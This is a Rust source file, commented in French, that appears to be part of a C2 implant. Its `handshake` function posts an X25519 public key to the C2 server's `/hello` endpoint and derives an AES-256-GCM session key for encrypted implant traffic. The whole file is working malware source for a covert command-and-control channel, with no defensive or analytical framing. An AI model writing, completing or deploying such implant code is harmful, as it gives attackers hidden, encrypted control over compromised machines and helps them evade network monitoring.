use aes_gcm::Key;
use aes_gcm::Aes256Gcm;
use base64::{engine::general_purpose::STANDARD as B64, Engine};
use commun::{
    crypto::{derive_session_key, generate_keypair},
    HelloRequest, HelloResponse,
};
use reqwest::Client;
use x25519_dalek::PublicKey;

/// Effectue le handshake X25519 avec le C2 et retourne la clé de session AES-256-GCM.
pub async fn handshake(client: &Client, c2_base: &str) -> Key<Aes256Gcm> {
    let (implant_secret, implant_pub) = generate_keypair();

    let req = HelloRequest {
        pub_key: B64.encode(implant_pub.as_bytes()),
    };

    let url = format!("{}/hello", c2_base);
    let resp: HelloResponse = client
        .post(&url)
        .json(&req)
        .send()
        .await
        .expect("hello send")
        .json()
        .await
        .expect("hello json");

    let server_bytes: [u8; 32] = B64
        .decode(&resp.pub_key)
        .expect("b64 decode server pub")
        .try_into()
        .expect("32 bytes");
    let server_pub = PublicKey::from(server_bytes);

    let shared = implant_secret.diffie_hellman(&server_pub);
    derive_session_key(shared)
}
